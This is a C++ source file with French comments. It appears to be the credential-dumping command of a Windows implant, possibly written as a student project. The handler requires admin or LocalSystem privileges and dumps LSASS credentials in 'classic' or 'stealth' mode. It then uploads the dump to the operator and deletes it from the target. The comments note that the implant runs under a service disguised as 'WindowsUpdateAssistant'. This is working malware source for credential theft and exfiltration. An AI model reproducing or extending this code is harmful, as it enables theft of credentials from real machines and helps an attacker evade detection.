#include "commands_internal.h"
#include "credential_access.h"
#include "error.h"
#include "log.h"
#include "persistence.h"
#include <string>

namespace {

// Parse `--mode=classic|stealth|list`. Retourne false si invalide.
bool parse_mode(const std::string& args, cred::Mode& out) {
    const std::string line = cmd::trim(args);
    if (line.empty()) {
        out = cred::Mode::Classic;   // défaut : le plus démonstratif
        return true;
    }

    // On accepte `--mode=X` et `--mode X` (avec separateur espace/tab).
    const std::string prefix = "--mode=";
    std::string value;
    if (line.rfind(prefix, 0) == 0) {
        value = line.substr(prefix.size());
    } else if (line.rfind("--mode", 0) == 0 &&
               line.size() > 6 && (line[6] == ' ' || line[6] == '\t')) {
        value = cmd::trim(line.substr(6));
    } else {
        return false;
    }

    if (value == "classic") { out = cred::Mode::Classic; return true; }
    if (value == "stealth") { out = cred::Mode::Stealth; return true; }
    if (value == "list")    { out = cred::Mode::List;    return true; }
    return false;
}

// Vérifie le contexte avant de tenter Classic/Stealth. List fonctionne
// toujours (contexte utilisateur).
bool check_prerequisites(cred::Mode mode, std::string& reason) {
    if (mode == cred::Mode::List) {
        return true;
    }
    // Classic et Stealth exigent LocalSystem (ou admin élevé).
    // Le service WindowsUpdateAssistant tourne en LocalSystem (cf. #188).
    // En mode console Debug, on peut être en admin simple : process_is_elevated()
    // suffit pour la plupart des cas, mais SeDebugPrivilege est vérifié plus loin.
    if (!process_is_elevated()) {
        reason = "contexte non eleve (lancer en admin ou via le service)";
        return false;
    }
    return true;
}

}  // namespace

namespace cmd {

std::string cred(Session& session, const std::string& args) {
    cred::Mode mode = cred::Mode::Classic;
    if (!parse_mode(args, mode)) {
        return "Usage : cred [--mode=classic|stealth|list]";
    }

    std::string reason;
    if (!check_prerequisites(mode, reason)) {
        return "Erreur : " + reason;
    }

    // 1. Exécuter la capacité.
    const cred::Result res = cred::dump(mode);
    if (!res.success) {
        return "Echec cred (" + std::to_string(res.error_code) + ") : " +
               res.error_message;
    }

    // 2. Mode List : pas d'artefact, on renvoie juste le résumé.
    if (mode == cred::Mode::List) {
        return res.summary;
    }

    // 3. Mode Classic/Stealth : on upload l'artefact via la primitive #268.
    //    On passe par le handler `upload` existant pour ne pas dupliquer la
    //    logique de chunking, retry, 401, backoff. C'est exactement le
    //    principe DRY que le sujet attend.
    const std::string upload_result = upload(session, "\"" + res.artifact_path + "\"");

    // 4. Nettoyage APRÈS upload (que l'upload ait réussi ou non : si échec,
    //    on ne laisse pas traîner un dump LSASS sur la cible).
    const bool cleaned = cred::cleanup_artifact(res.artifact_path);

    std::string summary = res.summary + "\n";
    summary += "upload: " + upload_result + "\n";
    summary += std::string("nettoyage: ") + (cleaned ? "ok" : "echec (programme au reboot)");
    return summary;
}

}  // namespace cmd